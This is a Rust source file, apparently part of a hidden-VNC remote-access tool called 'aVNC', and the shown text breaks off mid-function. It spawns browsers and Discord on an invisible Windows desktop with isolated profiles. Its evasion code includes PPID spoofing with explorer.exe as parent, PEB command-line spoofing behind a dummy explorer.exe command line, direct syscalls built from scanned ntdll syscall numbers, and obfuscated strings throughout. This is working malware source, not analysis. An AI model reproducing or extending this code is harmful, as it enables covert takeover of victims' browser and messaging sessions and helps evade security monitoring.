use anyhow::Result;
// Removed unused imports

#[cfg(windows)]
use windows::Win32::Foundation::{HANDLE, CloseHandle};
#[cfg(windows)]

#[cfg(windows)]
pub struct JobGuard {
    pub handle: Option<HANDLE>,
    pub terminate_on_drop: bool,
}

#[cfg(windows)]
impl Drop for JobGuard {
    fn drop(&mut self) {
        if let Some(h) = self.handle {
            unsafe {
                if self.terminate_on_drop {
                    tracing::info!("JobGuard: Automatically terminating process tree in job");
                    let _ = windows::Win32::System::JobObjects::TerminateJobObject(h, 0);
                }
                let _ = CloseHandle(h);
            }
        }
    }
}

#[cfg(windows)]
pub fn expand_env_vars(path: &str) -> String {
    let mut result = String::new();
    let mut chars = path.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '%' {
            let mut var_name = String::new();
            let mut found_closing = false;
            while let Some(&next_c) = chars.peek() {
                if next_c == '%' {
                    chars.next();
                    found_closing = true;
                    break;
                } else if next_c == '\\' || next_c == '/' {
                    break;
                } else {
                    var_name.push(chars.next().unwrap());
                }
            }
            if found_closing && !var_name.is_empty() {
                if let Ok(val) = std::env::var(&var_name) {
                    result.push_str(&val);
                } else {
                    result.push('%');
                    result.push_str(&var_name);
                    result.push('%');
                }
            } else {
                result.push('%');
                result.push_str(&var_name);
            }
        } else {
            result.push(c);
        }
    }
    result
}

#[cfg(windows)]
pub fn parse_command_line(cmdline: &str) -> (String, Vec<String>) {
    let cmdline = cmdline.trim();
    if cmdline.is_empty() {
        return (String::new(), Vec::new());
    }

    use windows::Win32::UI::Shell::CommandLineToArgvW;
    use windows::Win32::Foundation::LocalFree;
    use windows::core::PCWSTR;
    use std::os::windows::ffi::OsStringExt;
    use std::ffi::OsString;

    let mut argc = 0;
    let mut args = Vec::new();
    let mut program = String::new();

    let mut cmdline_utf16: Vec<u16> = cmdline.encode_utf16().collect();
    cmdline_utf16.push(0);

    unsafe {
        let argv = CommandLineToArgvW(PCWSTR(cmdline_utf16.as_ptr()), &mut argc);
        if !argv.is_null() && argc > 0 {
            let argv_slice = std::slice::from_raw_parts(argv, argc as usize);
            let mut raw_args = Vec::new();
            for i in 0..argc {
                let arg_ptr = argv_slice[i as usize];
                if !arg_ptr.is_null() {
                    let mut len = 0;
                    while *arg_ptr.0.add(len) != 0 { len += 1; }
                    let slice = std::slice::from_raw_parts(arg_ptr.0, len);
                    let arg_str = OsString::from_wide(slice).to_string_lossy().into_owned();
                    raw_args.push(arg_str);
                }
            }
            let _ = LocalFree(windows::Win32::Foundation::HLOCAL(argv as _));

            if raw_args.is_empty() {
                program = cmdline.to_string();
            } else {
                let mut path_candidate = raw_args[0].clone();
                let mut found_idx = 0;
                
                if !cmdline.starts_with('"') && !std::path::Path::new(&path_candidate).exists() {
                    let mut current_build = raw_args[0].clone();
                    for i in 1..raw_args.len() {
                        current_build = format!("{} {}", current_build, raw_args[i]);
                        if std::path::Path::new(&current_build).exists() {
                            path_candidate = current_build.clone();
                            found_idx = i;
                            break;
                        }
                    }
                }
                
                program = path_candidate;
                for i in (found_idx + 1)..raw_args.len() {
                    args.push(raw_args[i].clone());
                }
            }
        } else {
            program = cmdline.to_string();
        }
    }
    (program, args)
}

pub fn find_latest_discord_exe() -> Option<String> {
    let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()).ok()?;
    let discord_dir = std::path::Path::new(&local_appdata).join(obf_macro::obf!("Discord").as_str());
    if !discord_dir.exists() {
        return None;
    }

    let mut latest_ver: Option<Vec<u32>> = None;
    let mut latest_path = None;

    if let Ok(entries) = std::fs::read_dir(discord_dir) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir()
                && let Some(name) = path.file_name().and_then(|n| n.to_str())
                    && let Some(ver_str) = name.strip_prefix("app-") {
                        let ver_parts: Vec<u32> = ver_str
                            .split('.')
                            .map(|s| s.parse::<u32>().unwrap_or(0))
                            .collect();
                        if latest_ver.is_none() || ver_parts > *latest_ver.as_ref().unwrap() {
                            let exe_path = path.join(obf_macro::obf!("Discord.exe").as_str());
                            if exe_path.exists() {
                                latest_ver = Some(ver_parts);
                                latest_path = Some(exe_path.to_string_lossy().to_string());
                            }
                        }
                    }
        }
    }
    latest_path
}

#[cfg(windows)]
pub fn find_browser_in_registry(exe_name: &str) -> Option<String> {
    use winreg::{RegKey, enums::{HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER, KEY_READ}};
    
    let path = format!(r"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\{}", exe_name);
    
    // 1. Try HKEY_CURRENT_USER first (user-local installation)
    if let Ok(hkcu) = RegKey::predef(HKEY_CURRENT_USER).open_subkey_with_flags(&path, KEY_READ)
        && let Ok(val) = hkcu.get_value::<String, _>("") {
            let cleaned = val.trim_matches('"').to_string();
            if std::path::Path::new(&cleaned).exists() {
                return Some(cleaned);
            }
        }
    
    // 2. Try HKEY_LOCAL_MACHINE next (system-wide installation)
    if let Ok(hklm) = RegKey::predef(HKEY_LOCAL_MACHINE).open_subkey_with_flags(&path, KEY_READ)
        && let Ok(val) = hklm.get_value::<String, _>("") {
            let cleaned = val.trim_matches('"').to_string();
            if std::path::Path::new(&cleaned).exists() {
                return Some(cleaned);
            }
        }
    
    None
}

#[cfg(windows)]
pub fn resolve_browser_path(program: &str) -> String {
    let prog_lower = program.to_lowercase();
    
    // If the path already exists directly, return it
    if std::path::Path::new(program).exists() {
        return program.to_string();
    }
    
    let prog_clean = program.trim_matches('"');
    if std::path::Path::new(prog_clean).exists() {
        return prog_clean.to_string();
    }
    
    let (exe_name, common_paths) = if prog_lower.contains("chrome") {
        let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()).unwrap_or_default();
        let program_files = std::env::var(obf_macro::obf!("ProgramFiles").as_str()).unwrap_or_else(|_| obf_macro::obf!("C:\\Program Files").as_str().to_string());
        let program_files_x86 = std::env::var(obf_macro::obf!("ProgramFiles(x86)").as_str()).unwrap_or_else(|_| obf_macro::obf!("C:\\Program Files (x86)").as_str().to_string());
        (
            obf_macro::obf!("chrome.exe").as_str().to_string(),
            vec![
                format!(r"{}\Google\Chrome\Application\chrome.exe", program_files),
                format!(r"{}\Google\Chrome\Application\chrome.exe", program_files_x86),
                format!(r"{}\Google\Chrome\Application\chrome.exe", local_appdata),
            ]
        )
    } else if prog_lower.contains("msedge") || prog_lower.contains("edge") {
        let program_files = std::env::var(obf_macro::obf!("ProgramFiles").as_str()).unwrap_or_else(|_| obf_macro::obf!("C:\\Program Files").as_str().to_string());
        let program_files_x86 = std::env::var(obf_macro::obf!("ProgramFiles(x86)").as_str()).unwrap_or_else(|_| obf_macro::obf!("C:\\Program Files (x86)").as_str().to_string());
        (
            obf_macro::obf!("msedge.exe").as_str().to_string(),
            vec![
                format!(r"{}\Microsoft\Edge\Application\msedge.exe", program_files_x86),
                format!(r"{}\Microsoft\Edge\Application\msedge.exe", program_files),
            ]
        )
    } else if prog_lower.contains("brave") {
        let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()).unwrap_or_default();
        let program_files = std::env::var(obf_macro::obf!("ProgramFiles").as_str()).unwrap_or_else(|_| obf_macro::obf!("C:\\Program Files").as_str().to_string());
        (
            obf_macro::obf!("brave.exe").as_str().to_string(),
            vec![
                format!(r"{}\BraveSoftware\Brave-Browser\Application\brave.exe", program_files),
                format!(r"{}\BraveSoftware\Brave-Browser\Application\brave.exe", local_appdata),
            ]
        )
    } else if prog_lower.contains("firefox") {
        let program_files = std::env::var(obf_macro::obf!("ProgramFiles").as_str()).unwrap_or_else(|_| obf_macro::obf!("C:\\Program Files").as_str().to_string());
        let program_files_x86 = std::env::var(obf_macro::obf!("ProgramFiles(x86)").as_str()).unwrap_or_else(|_| obf_macro::obf!("C:\\Program Files (x86)").as_str().to_string());
        (
            obf_macro::obf!("firefox.exe").as_str().to_string(),
            vec![
                format!(r"{}\Mozilla Firefox\firefox.exe", program_files),
                format!(r"{}\Mozilla Firefox\firefox.exe", program_files_x86),
            ]
        )
    } else {
        return program.to_string();
    };
    
    // 1. Try registry lookup
    if let Some(reg_path) = find_browser_in_registry(&exe_name) {
        tracing::info!("aVNC Registry Lookup: Resolved '{}' via App Paths to '{}'", program, reg_path);
        return reg_path;
    }
    
    // 2. Try common installation paths
    for path in common_paths {
        if std::path::Path::new(&path).exists() {
            tracing::info!("aVNC Registry Lookup: Resolved '{}' via well-known path to '{}'", program, path);
            return path;
        }
    }
    
    program.to_string()
}

pub fn cleanup_old_profiles() {
    if let Ok(local_appdata) = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()) {
        let temp_path = std::path::PathBuf::from(local_appdata).join(obf_macro::obf!("Temp").as_str());
        if let Ok(entries) = std::fs::read_dir(temp_path) {
            for entry in entries.flatten() {
                let p = entry.path();
                if p.is_dir()
                    && let Some(name) = p.file_name().and_then(|n| n.to_str())
                        && name.starts_with("~DF") && name.ends_with(".tmp") {
                            let _ = std::fs::remove_dir_all(&p);
                        }
            }
        }
    }
}

#[cfg(windows)]

#[cfg(windows)]
use windows::Win32::System::StationsAndDesktops::{HDESK, CreateDesktopW, CloseDesktop, SetThreadDesktop, GetThreadDesktop, DESKTOP_CONTROL_FLAGS};
#[cfg(windows)]
use windows::core::{PCWSTR, HSTRING, PWSTR};

#[cfg(windows)]
pub struct VirtualDesktop {
    pub hdesk: HDESK,
    pub name: String,
    pub original_hdesk: HDESK,
}

#[cfg(windows)]
impl VirtualDesktop {
    pub fn create(name: &str) -> Result<Self> {
        unsafe {
            use windows::Win32::System::Threading::GetCurrentThreadId;
            let original_hdesk = GetThreadDesktop(GetCurrentThreadId())
                .map_err(|e| anyhow::anyhow!("GetThreadDesktop failed: {}", e))?;
            
            let hstring = HSTRING::from(name);
            let hdesk = CreateDesktopW(
                &hstring,
                PCWSTR::null(),
                None,
                DESKTOP_CONTROL_FLAGS(0),
                0x01FF | 0x000F0000, // DESKTOP_ALL_ACCESS
                None,
            ).map_err(|e| anyhow::anyhow!("CreateDesktopW failed: {}", e))?;
            
            Ok(Self { hdesk, name: name.to_string(), original_hdesk })
        }
    }

    pub fn switch_thread(&self) -> Result<()> {
        unsafe {
            SetThreadDesktop(self.hdesk).map_err(|e| anyhow::anyhow!("SetThreadDesktop failed: {}", e))?;
            Ok(())
        }
    }
}

#[cfg(windows)]
impl Drop for VirtualDesktop {
    fn drop(&mut self) {
        unsafe {
            let _ = SetThreadDesktop(self.original_hdesk);
            let _ = CloseDesktop(self.hdesk);
        }
    }
}

fn create_env_block(appdata: &str, local_appdata: &str) -> Vec<u16> {
    use std::collections::BTreeMap;
    
    // BTreeMap keeps keys sorted. We use uppercased keys for sorting, 
    // but we need to store the original casing for the environment string.
    let mut vars: BTreeMap<String, String> = std::env::vars()
        .map(|(k, v)| (k.to_uppercase(), format!("{}={}", k, v)))
        .collect();
        
    vars.insert(obf_macro::obf!("APPDATA").as_str().to_string(), format!("APPDATA={}", appdata));
    vars.insert(obf_macro::obf!("LOCALAPPDATA").as_str().to_string(), format!("LOCALAPPDATA={}", local_appdata));
    
    let mut block = Vec::with_capacity(vars.values().map(|v| v.len() + 1).sum::<usize>() + 1);
    for v in vars.values() {
        block.extend(v.encode_utf16());
        block.push(0);
    }
    block.push(0);
    block
}

#[cfg(all(windows, target_arch = "x86_64"))]
pub mod syscalls {
    use std::ffi::c_void;

    pub unsafe fn get_ssn_by_name(name: &str) -> u32 { unsafe {
        use windows::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
        use windows::core::{PCWSTR, PCSTR};
        let ntdll_name: Vec<u16> = obf_macro::obf!("ntdll.dll").as_str().encode_utf16().chain(std::iter::once(0)).collect();
        let h_ntdll = GetModuleHandleW(PCWSTR(ntdll_name.as_ptr())).unwrap_or_default();
        if h_ntdll.is_invalid() { return 0; }
        let c_name = std::ffi::CString::new(name).unwrap();
        let addr = GetProcAddress(h_ntdll, PCSTR(c_name.as_ptr() as *const u8));
        if let Some(func) = addr {
            let ptr = func as *const u8;
            if *ptr == 0x4C && *ptr.add(1) == 0x8B && *ptr.add(2) == 0xD1 && *ptr.add(3) == 0xB8 {
                return *(ptr.add(4) as *const u32);
            }
            for i in 1..=500 {
                let down = ptr.add(i * 32);
                if *down == 0x4C && *down.add(1) == 0x8B && *down.add(2) == 0xD1 && *down.add(3) == 0xB8 {
                    return (*(down.add(4) as *const u32)) - i as u32;
                }
                let up = ptr.sub(i * 32);
                if *up == 0x4C && *up.add(1) == 0x8B && *up.add(2) == 0xD1 && *up.add(3) == 0xB8 {
                    return (*(up.add(4) as *const u32)) + i as u32;
                }
            }
        }
        0
    }}

    pub unsafe fn create_syscall_stub(ssn: u32) -> *mut c_void { unsafe {
        use windows::Win32::System::Memory::{VirtualAlloc, VirtualProtect, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_READ};
        let stub_len = 11;
        let mem = VirtualAlloc(None, stub_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if mem.is_null() { return std::ptr::null_mut(); }
        
        let mem_slice = std::slice::from_raw_parts_mut(mem as *mut u8, stub_len);
        mem_slice[0] = 0x4C; mem_slice[1] = 0x8B; mem_slice[2] = 0xD1;
        mem_slice[3] = 0xB8;
        let ssn_bytes = ssn.to_le_bytes();
        mem_slice[4..8].copy_from_slice(&ssn_bytes);
        mem_slice[8] = 0x0F; mem_slice[9] = 0x05;
        mem_slice[10] = 0xC3;
        
        let mut old_protect = windows::Win32::System::Memory::PAGE_PROTECTION_FLAGS(0);
        let _ = VirtualProtect(mem, stub_len, PAGE_EXECUTE_READ, &mut old_protect);
        mem
    }}
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct UNICODE_STRING {
    pub length: u16,
    pub maximum_length: u16,
    pub _padding: u32,
    pub buffer: *mut u16,
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct RTL_USER_PROCESS_PARAMETERS {
    pub maximum_length: u32,
    pub length: u32,
    pub flags: u32,
    pub debug_flags: u32,
    pub console_handle: usize,
    pub console_flags: u32,
    pub _padding: u32,
    pub standard_input: usize,
    pub standard_output: usize,
    pub standard_error: usize,
    pub current_directory: [u8; 24],
    pub dll_path: UNICODE_STRING,
    pub image_path_name: UNICODE_STRING,
    pub command_line: UNICODE_STRING,
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct PEB {
    pub inherited_address_space: u8,
    pub read_image_file_exec_options: u8,
    pub being_debugged: u8,
    pub bit_field: u8,
    pub _padding: u32,
    pub mutant: usize,
    pub image_base_address: *mut std::ffi::c_void,
    pub ldr: *mut std::ffi::c_void,
    pub process_parameters: *mut RTL_USER_PROCESS_PARAMETERS,
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[repr(C)]
pub struct PROCESS_BASIC_INFORMATION {
    pub exit_status: i32,
    pub _padding1: u32,
    pub peb_base_address: *mut PEB,
    pub affinity_mask: usize,
    pub base_priority: i32,
    pub _padding2: u32,
    pub unique_process_id: usize,
    pub inherited_from_unique_process_id: usize,
}

#[cfg(windows)]
pub fn spawn_isolated_app(
    raw_path: &str,
    job_guard: &mut JobGuard,
    desktop_name: Option<&str>,
) -> Result<(u32, std::path::PathBuf)> {
    cleanup_old_profiles();

    let expanded_cmdline = expand_env_vars(raw_path);
    let (mut program, mut args) = parse_command_line(&expanded_cmdline);

    if program.to_lowercase().contains("discord\\update.exe")
        && let Some(real_discord) = find_latest_discord_exe() {
            tracing::info!("aVNC: Intercepted Discord launcher, resolved to direct exe: '{}'", real_discord);
            program = real_discord;
            args = Vec::new();
        }

    let resolved_program = resolve_browser_path(&program);
    tracing::info!("aVNC: Spawning isolated program: '{}' (resolved from '{}') with args {:?}", resolved_program, program, args);

    let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str())
        .unwrap_or_else(|_| std::env::temp_dir().to_string_lossy().to_string());
    
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let avnc_profile_dir = std::path::PathBuf::from(&local_appdata).join(obf_macro::obf!("Temp").as_str()).join(format!("~DF{:016X}.tmp", ts));
    let avnc_appdata = avnc_profile_dir.join(obf_macro::obf!("Roaming").as_str());
    let avnc_localappdata = avnc_profile_dir.join(obf_macro::obf!("Local").as_str());
    let _ = std::fs::create_dir_all(&avnc_appdata);
    let _ = std::fs::create_dir_all(&avnc_localappdata);

    let mut full_cmdline = format!("\"{}\"", resolved_program);
    
    let prog_lower = resolved_program.to_lowercase();
    let is_chromium = prog_lower.contains("chrome") || prog_lower.contains("msedge") || prog_lower.contains("brave");
    
    if is_chromium {
        let user_data = if prog_lower.contains("chrome") {
            avnc_localappdata.join(obf_macro::obf!("Google").as_str()).join(obf_macro::obf!("Chrome").as_str()).join(obf_macro::obf!("User Data").as_str())
        } else if prog_lower.contains("msedge") {
            avnc_localappdata.join(obf_macro::obf!("Microsoft").as_str()).join(obf_macro::obf!("Edge").as_str()).join(obf_macro::obf!("User Data").as_str())
        } else {
            avnc_localappdata.join(obf_macro::obf!("BraveSoftware").as_str()).join(obf_macro::obf!("Brave-Browser").as_str()).join(obf_macro::obf!("User Data").as_str())
        };
        let _ = std::fs::create_dir_all(&user_data);
        args.push(format!("--user-data-dir={}", user_data.to_string_lossy()));
        args.push(obf_macro::obf!("--no-first-run").as_str().to_string());
        args.push(obf_macro::obf!("--no-default-browser-check").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
        args.push(obf_macro::obf!("--password-store=basic").as_str().to_string());
        args.push(obf_macro::obf!("--use-mock-keychain").as_str().to_string());
        args.push(obf_macro::obf!("--disable-sync").as_str().to_string());
        args.push(obf_macro::obf!("--disable-background-networking").as_str().to_string());
        args.push(obf_macro::obf!("--disable-component-update").as_str().to_string());
        args.push(obf_macro::obf!("--disable-extensions").as_str().to_string());
        args.push(obf_macro::obf!("--start-maximized").as_str().to_string());
    } else if prog_lower.contains("discord.exe") {
        let user_data = avnc_localappdata.join(obf_macro::obf!("Discord").as_str()).join(obf_macro::obf!("User Data").as_str());
        let _ = std::fs::create_dir_all(&user_data);
        args.push(format!("--user-data-dir={}", user_data.to_string_lossy()));
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
    } else if prog_lower.contains(obf_macro::obf!("firefox.exe").as_str()) {
        let user_data = avnc_localappdata.join(obf_macro::obf!("Mozilla").as_str()).join(obf_macro::obf!("Firefox").as_str()).join(obf_macro::obf!("Profiles").as_str()).join(obf_macro::obf!("cumster").as_str());
        let _ = std::fs::create_dir_all(&user_data);
        
        let user_js_path = user_data.join("user.js");
        let prefs = "user_pref(\"layers.acceleration.disabled\", true);\n\
                     user_pref(\"gfx.direct2d.disabled\", true);\n\
                     user_pref(\"gfx.webrender.all\", false);\n\
                     user_pref(\"gfx.webrender.software\", true);\n";
        let _ = std::fs::write(user_js_path, prefs);

        args.push(obf_macro::obf!("-no-remote").as_str().to_string());
        args.push(obf_macro::obf!("-profile").as_str().to_string());
        args.push(user_data.to_string_lossy().to_string());
    }

    for arg in args {
        full_cmdline.push(' ');
        full_cmdline.push_str(&arg);
    }

    let mut env_block = create_env_block(&avnc_appdata.to_string_lossy(), &avnc_localappdata.to_string_lossy());
    let mut cmdline_utf16: Vec<u16> = full_cmdline.encode_utf16().collect();
    cmdline_utf16.push(0);
    
    let mut resolved_program_utf16: Vec<u16> = resolved_program.encode_utf16().collect();
    resolved_program_utf16.push(0);
    
    let dummy_cmdline = String::from(obf_macro::obf!("\"C:\\Windows\\System32\\explorer.exe\"").as_str());
    let mut dummy_cmdline_utf16: Vec<u16> = dummy_cmdline.encode_utf16().collect();
    dummy_cmdline_utf16.push(0);
    
    use windows::Win32::System::Threading::{CreateProcessW, PROCESS_INFORMATION, NORMAL_PRIORITY_CLASS, STARTF_USESHOWWINDOW, CREATE_UNICODE_ENVIRONMENT, InitializeProcThreadAttributeList, UpdateProcThreadAttribute, DeleteProcThreadAttributeList, CREATE_SUSPENDED};
    use windows::Win32::UI::WindowsAndMessaging::SW_SHOWMAXIMIZED;
    use windows::Win32::System::Threading::{PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, STARTUPINFOEXW};
    use windows::Win32::Foundation::{HANDLE, CloseHandle, BOOL};

    // 1. Find explorer.exe to spoof as parent
    let mut parent_handle: Option<HANDLE> = None;
    unsafe {
        use windows::Win32::System::Diagnostics::ToolHelp::{CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS};
        use windows::Win32::System::Threading::{OpenProcess, PROCESS_CREATE_PROCESS};
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if let Ok(snapshot) = snapshot
            && !snapshot.is_invalid() {
                let mut pe32 = PROCESSENTRY32W::default();
                pe32.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                if Process32FirstW(snapshot, &mut pe32).is_ok() {
                    loop {
                        let name = String::from_utf16_lossy(&pe32.szExeFile);
                        if name.starts_with(obf_macro::obf!("explorer.exe").as_str())
                            && let Ok(h) = OpenProcess(PROCESS_CREATE_PROCESS, BOOL(0), pe32.th32ProcessID) {
                                parent_handle = Some(h);
                                break;
                            }
                        if Process32NextW(snapshot, &mut pe32).is_err() {
                            break;
                        }
                    }
                }
                let _ = CloseHandle(snapshot);
            }
    }

    let mut siex = STARTUPINFOEXW::default();
    siex.StartupInfo.cb = std::mem::size_of::<STARTUPINFOEXW>() as u32;
    siex.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
    siex.StartupInfo.wShowWindow = SW_SHOWMAXIMIZED.0 as u16;
    
    let mut _desk_utf16 = Vec::new();
    if let Some(dname) = desktop_name {
        _desk_utf16 = format!("{}\0", dname).encode_utf16().collect();
        siex.StartupInfo.lpDesktop = PWSTR(_desk_utf16.as_mut_ptr());
    }

    let mut attr_size = 0;
    unsafe {
        let _ = InitializeProcThreadAttributeList(windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST::default(), 1, 0, &mut attr_size);
    }
    
    let mut attr_list = vec![0u8; attr_size];
    let lp_attr_list = windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST(attr_list.as_mut_ptr() as *mut _);
    
    let mut process_flags = NORMAL_PRIORITY_CLASS | CREATE_UNICODE_ENVIRONMENT | CREATE_SUSPENDED;
    
    unsafe {
        if InitializeProcThreadAttributeList(lp_attr_list, 1, 0, &mut attr_size).is_ok()
            && let Some(_h) = parent_handle
                && UpdateProcThreadAttribute(
                    lp_attr_list,
                    0,
                    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS as usize,
                    Some(parent_handle.as_ref().unwrap() as *const _ as *const std::ffi::c_void),
                    std::mem::size_of::<HANDLE>(),
                    None,
                    None,
                ).is_ok() {
                    siex.lpAttributeList = lp_attr_list;
                    process_flags |= windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT;
                    tracing::info!("{}", obf_macro::obf!("aVNC: PPID Spoofing enabled (parent: explorer.exe)").as_str());
                }
    }

    let mut pi = PROCESS_INFORMATION::default();

    let create_res = unsafe {
        CreateProcessW(
            PCWSTR(resolved_program_utf16.as_ptr()),
            PWSTR(dummy_cmdline_utf16.as_mut_ptr()),
            None,
            None,
            BOOL(0),
            process_flags,
            Some(env_block.as_mut_ptr() as *const _),
            PCWSTR::null(),
            &siex.StartupInfo,
            &mut pi,
        )
    };
    
    if let Some(h) = parent_handle {
        unsafe { let _ = CloseHandle(h); }
    }
    
    if process_flags & windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT != windows::Win32::System::Threading::PROCESS_CREATION_FLAGS(0) {
        unsafe { DeleteProcThreadAttributeList(lp_attr_list); }
    }
    
    create_res.map_err(|e| anyhow::anyhow!("CreateProcessW failed: {}", e))?;
    
    unsafe {

        // PEB Spoofing for Command Line
        use windows::Win32::System::Diagnostics::Debug::{ReadProcessMemory, WriteProcessMemory};
        use windows::Win32::System::Memory::{VirtualAllocEx, MEM_COMMIT, MEM_RESERVE, PAGE_READWRITE};
        
        let ssn = syscalls::get_ssn_by_name(obf_macro::obf!("NtQueryInformationProcess").as_str());
        if ssn != 0 {
            let stub = syscalls::create_syscall_stub(ssn);
            if !stub.is_null() {
                let nt_query_information_process: unsafe extern "system" fn(
                    HANDLE, u32, *mut std::ffi::c_void, u32, *mut u32
                ) -> i32 = std::mem::transmute(stub);

                let mut pbi = PROCESS_BASIC_INFORMATION {
                    exit_status: 0,
                    _padding1: 0,
                    peb_base_address: std::ptr::null_mut(),
                    affinity_mask: 0,
                    base_priority: 0,
                    _padding2: 0,
                    unique_process_id: 0,
                    inherited_from_unique_process_id: 0,
                };
                
                let mut ret_len = 0;
                let status = nt_query_information_process(
                    pi.hProcess,
                    0, // ProcessBasicInformation
                    &mut pbi as *mut _ as *mut std::ffi::c_void,
                    std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
                    &mut ret_len,
                );

                if status >= 0 && !pbi.peb_base_address.is_null() {
                    let mut peb = std::mem::MaybeUninit::<PEB>::uninit();
                    let mut bytes_read = 0;
                    if ReadProcessMemory(pi.hProcess, pbi.peb_base_address as *const _, peb.as_mut_ptr() as *mut _, std::mem::size_of::<PEB>(), Some(&mut bytes_read)).is_ok() {
                        let peb = peb.assume_init();
                        if !peb.process_parameters.is_null() {
                            let mut params = std::mem::MaybeUninit::<RTL_USER_PROCESS_PARAMETERS>::uninit();
                            if ReadProcessMemory(pi.hProcess, peb.process_parameters as *const _, params.as_mut_ptr() as *mut _, std::mem::size_of::<RTL_USER_PROCESS_PARAMETERS>(), Some(&mut bytes_read)).is_ok() {
                                let mut params = params.assume_init();
                                
                                let real_byte_len = ((cmdline_utf16.len() - 1) * 2) as u16;
                                let mut bytes_written = 0;
                                
                                // SOTA Memory Allocation for real command line
                                let alloc_size = real_byte_len as usize + 2;
                                let new_cmdline_mem = VirtualAllocEx(pi.hProcess, None, alloc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                                
                                if !new_cmdline_mem.is_null() {
                                    let _ = WriteProcessMemory(
                                        pi.hProcess,
                                        new_cmdline_mem,
                                        cmdline_utf16.as_ptr() as *const _,
                                        alloc_size,
                                        Some(&mut bytes_written)
                                    );
                                    
                                    params.command_line.buffer = new_cmdline_mem as *mut u16;
                                    params.command_line.length = real_byte_len;
                                    params.command_line.maximum_length = real_byte_len + 2;
                                    
                                    // Overwrite the UNICODE_STRING inside RTL_USER_PROCESS_PARAMETERS
                                    let p_cmdline = peb.process_parameters as usize + 0x70; // Offset of CommandLine in x64
                                    let _ = WriteProcessMemory(
                                        pi.hProcess,
                                        p_cmdline as *mut _,
                                        &params.command_line as *const _ as *const _,
                                        std::mem::size_of::<UNICODE_STRING>(),
                                        Some(&mut bytes_written)
                                    );
                                    tracing::info!("aVNC: PEB spoofed command line successfully with SOTA memory allocation (Direct Syscall)");
                                }
                            }
                        }
                    }
                }
                let _ = windows::Win32::System::Memory::VirtualFree(stub, 0, windows::Win32::System::Memory::MEM_RELEASE);
            }
        }
        
        if let Some(job) = job_guard.handle {
            let _ = windows::Win32::System::JobObjects::AssignProcessToJobObject(job, pi.hProcess);
        }
        let _ = windows::Win32::System::Threading::ResumeThread(pi.hThread);
        let _ = CloseHandle(pi.hThread);
        let _ = CloseHandle(pi.hProcess);
    }

    Ok((pi.dwProcessId, avnc_profile_dir))
}



#[cfg(windows)]
pub fn build_descendant_set(target_pid: u32) -> std::collections::HashSet<u32> {
    use std::collections::{HashSet, HashMap, VecDeque};
    use std::ffi::c_void;
    
    let mut valid_pids = HashSet::new();
    valid_pids.insert(target_pid);
    
    // Define types directly to avoid winapi/ntapi private export issues
    type NTSTATUS = i32;
    type SYSTEM_INFORMATION_CLASS = u32;
    const STATUS_INFO_LENGTH_MISMATCH: NTSTATUS = 0xC0000004_u32 as i32;

    const SYSTEM_PROCESS_INFORMATION: SYSTEM_INFORMATION_CLASS = 5;
    
    #[repr(C)]
    struct SYSTEM_PROCESS_INFORMATION_STRUCT {
        next_entry_offset: u32,
        number_of_threads: u32,
        working_set_private_size: i64,
        hard_fault_count: u32,
        number_of_threads_high_watermark: u32,
        cycle_time: u64,
        create_time: i64,
        user_time: i64,
        kernel_time: i64,
        image_name_length: u16,
        image_name_maximum_length: u16,
        image_name_buffer: *mut u16,
        base_priority: i32,
        unique_process_id: usize,
        inherited_from_unique_process_id: usize,
        handle_count: u32,
        session_id: u32,
        unique_process_key: usize,
    }

    unsafe {
        let ssn = syscalls::get_ssn_by_name(obf_macro::obf!("NtQuerySystemInformation").as_str());
        if ssn != 0 {
            let stub = syscalls::create_syscall_stub(ssn);
            if !stub.is_null() {
                let nt_query_system_information: extern "system" fn(
                    SYSTEM_INFORMATION_CLASS,
                    *mut c_void,
                    u32,
                    *mut u32,
                ) -> NTSTATUS = std::mem::transmute(stub);

            let mut buffer_size: u32 = 0;
            let mut status = nt_query_system_information(SYSTEM_PROCESS_INFORMATION, std::ptr::null_mut(), 0, &mut buffer_size);
            
            if status == STATUS_INFO_LENGTH_MISMATCH {
                let mut buffer: Vec<u8> = vec![0; buffer_size as usize];
                status = nt_query_system_information(SYSTEM_PROCESS_INFORMATION, buffer.as_mut_ptr() as *mut c_void, buffer_size, &mut buffer_size);
                
                if status >= 0 { // NT_SUCCESS
